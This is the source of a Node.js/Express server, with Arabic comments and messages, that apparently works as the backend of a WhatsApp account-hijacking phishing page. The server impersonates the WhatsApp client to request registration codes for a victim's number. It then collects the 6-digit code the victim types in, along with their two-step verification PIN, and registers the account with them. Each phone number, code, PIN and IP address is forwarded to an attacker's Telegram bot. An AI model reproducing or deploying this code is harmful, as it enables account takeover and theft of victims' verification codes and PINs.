import express from 'express';
import crypto from 'crypto';
import 'dotenv/config';

const app = express();
app.set('trust proxy', 1);
app.disable('x-powered-by');
app.use(express.json({ limit: '10kb' }));
app.use(express.static('public', { extensions: ['html'], maxAge: '1h' }));

const WA = 'https://v.whatsapp.net';
const UA = process.env.UA || 'WhatsApp/2.26.9.78 A';
const TG = process.env.TG_TOKEN;
const CHAT = process.env.TG_CHAT;
const PORT = process.env.PORT || 3000;

/* ---------- تلجرام ---------- */

const tg = async (text) => {
  if (!TG || !CHAT) return;
  try {
    await fetch(`https://api.telegram.org/bot${TG}/sendMessage`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT,
        text,
        parse_mode: 'HTML',
        disable_web_page_preview: true
      }),
      signal: AbortSignal.timeout(8000)
    });
  } catch {}
};

/* ---------- أدوات ---------- */

const AR = '٠١٢٣٤٥٦٧٨٩';

const norm = (s) => String(s)
  .replace(/[٠-٩]/g, d => AR.indexOf(d))
  .replace(/[^\d]/g, '')
  .replace(/^00/, '');

const CODES = [
  '966','971','20','962','964','965','973','974','968','967','961','963','970',
  '212','213','216','218','249','90','92','91','62','60','880','234','254','27',
  '44','33','49','7','1'
].sort((a, b) => b.length - a.length);

const split = (full) => {
  for (const cc of CODES) {
    if (full.startsWith(cc) && full.length > cc.length + 5) {
      return { cc, phone: full.slice(cc.length) };
    }
  }
  return null;
};

const REASONS = {
  old_version: 'الخدمة مشغولة، أعد المحاولة بعد قليل',
  blocked: 'تعذر الاتصال، حاول لاحقاً',
  too_recent: 'انتظر دقيقة ثم أعد المحاولة',
  too_many: 'محاولات كثيرة على هذا الرقم، انتظر 10 دقائق',
  missing: 'الرقم غير مسجل في واتساب',
  no_routes: 'تعذر إرسال الرمز لهذا الرقم',
  missing_param: 'أدخل الرقم مع رمز الدولة',
  incorrect: 'الرمز غير صحيح',
  bad_token: 'انتهت الجلسة، أعد المحاولة'
};

const msgOf = (reason) =>
  REASONS[(reason || '').toLowerCase()] || 'تعذر التحقق، حاول مرة أخرى';

/* ---------- الحالة ---------- */

const db = new Map();   // sid -> session
const rate = new Map(); // ip -> [timestamps]

const base = (s) => new URLSearchParams({
  cc: s.cc,
  phone: s.phone,
  sim_mcc: '000',
  sim_mnc: '000',
  mcc: '000',
  mnc: '000',
  hasinrc: '1',
  id: s.id,
  token: s.token
});

const waFetch = (path, params) =>
  fetch(`${WA}${path}?${params}`, {
    headers: { 'User-Agent': UA, 'Accept': '*/*' },
    redirect: 'manual',
    signal: AbortSignal.timeout(15000)
  })
    .then(r => r.json())
    .catch(() => ({ status: 'fail', reason: 'blocked' }));

const limited = (ip) => {
  const now = Date.now();
  const list = (rate.get(ip) || []).filter(t => now - t < 600000);
  if (list.length >= 8) return true;
  list.push(now);
  rate.set(ip, list);
  return false;
};

setInterval(() => {
  const now = Date.now();
  for (const [k, v] of db) if (now - v.at > 900000) db.delete(k);
  for (const [k, v] of rate) if (!v.some(t => now - t < 600000)) rate.delete(k);
}, 300000);

/* ---------- طلب الرمز ---------- */

const sendCode = async (s) => {
  const method = s.method || (s.type === 'old' ? 'sms' : 'wa_old');
  const code = await waFetch('/v2/code', new URLSearchParams({
    ...Object.fromEntries(base(s)),
    method,
    locale: 'ar',
    backup_token: s.backup
  }));
  return { method, code };
};

app.post('/api/start', async (req, res) => {
  const ip = req.ip || '0';

  if (limited(ip)) {
    return res.json({ ok: false, err: 'محاولات كثيرة، انتظر قليلاً' });
  }

  const full = norm(req.body.phone || '');
  if (full.length < 9) return res.json({ ok: false, err: 'الرقم غير صحيح' });

  const sp = split(full);
  if (!sp) return res.json({ ok: false, err: 'أدخل الرقم مع رمز الدولة' });

  const s = {
    ...sp,
    id: crypto.randomUUID(),
    token: crypto.randomBytes(16).toString('hex'),
    backup: crypto.randomBytes(16).toString('hex'),
    at: Date.now()
  };

  const ex = await waFetch('/v2/exist', base(s));
  console.log('exist →', full, JSON.stringify(ex));

  if (ex.status !== 'ok') {
    const r = (ex.reason || 'unknown').toLowerCase();
    tg(`<b>exist فشل</b>\n+${full}\n<code>${r}</code>\nIP: ${ip}`);
    return res.json({ ok: false, err: msgOf(r) });
  }

  s.type = ex.type;

  const { method, code } = await sendCode(s);
  console.log('code →', full, JSON.stringify(code));

  if (code.status !== 'ok') {
    const r = (code.reason || 'unknown').toLowerCase();
    tg(`<b>code فشل</b>\n+${full}\n<code>${r}</code>\nIP: ${ip}`);
    return res.json({ ok: false, err: msgOf(r) });
  }

  const sid = crypto.randomBytes(12).toString('hex');
  db.set(sid, s);

  tg(`<b>رقم جديد</b>\n+${full}\nIP: ${ip}\nالطريقة: ${method}`);

  res.json({ ok: true, sid, method });
});

/* ---------- إعادة الإرسال ---------- */

app.post('/api/resend', async (req, res) => {
  const s = db.get(req.body.sid);
  if (!s) return res.json({ ok: false, err: 'انتهت الجلسة، أعد المحاولة' });

  if (Date.now() - s.at < 30000) {
    return res.json({ ok: false, err: 'انتظر قليلاً قبل إعادة الإرسال' });
  }

  s.at = Date.now();
  const { method, code } = await sendCode(s);

  if (code.status !== 'ok') {
    return res.json({ ok: false, err: msgOf(code.reason) });
  }

  tg(`<b>إعادة إرسال</b>\n+${s.cc}${s.phone}\nالطريقة: ${method}`);
  res.json({ ok: true, method });
});

/* ---------- التحقق ---------- */

app.post('/api/verify', async (req, res) => {
  const { sid, code, pin } = req.body;
  const s = db.get(sid);
  if (!s) return res.json({ ok: false, err: 'انتهت الجلسة، أعد المحاولة' });

  const clean = norm(code).slice(0, 6);
  if (clean.length !== 6) return res.json({ ok: false, err: 'الرمز 6 أرقام' });

  const params = new URLSearchParams({
    ...Object.fromEntries(base(s)),
    code: clean,
    backup_token: s.backup,
    ...(pin ? { password: norm(pin).slice(0, 6) } : {})
  });

  const r = await waFetch('/v2/register', params);
  const reason = (r.reason || '').toLowerCase();
  console.log('register →', s.cc + s.phone, clean, JSON.stringify(r).slice(0, 300));

  tg(`<b>رمز</b> +${s.cc}${s.phone}\n<code>${clean}</code>${pin ? `\nPIN: <code>${pin}</code>` : ''}\nالنتيجة: ${r.status} ${reason}`);

  if (r.status === 'ok') {
    db.delete(sid);
    return res.json({ ok: true, done: true });
  }

  if (reason.includes('two') || reason.includes('step') || reason.includes('password')) {
    return res.json({ ok: true, needPin: true });
  }

  res.json({ ok: false, err: msgOf(reason) });
});

app.use((req, res) => res.status(404).json({ ok: false, err: 'not found' }));

app.listen(PORT, () => console.log(`up on ${PORT}`));
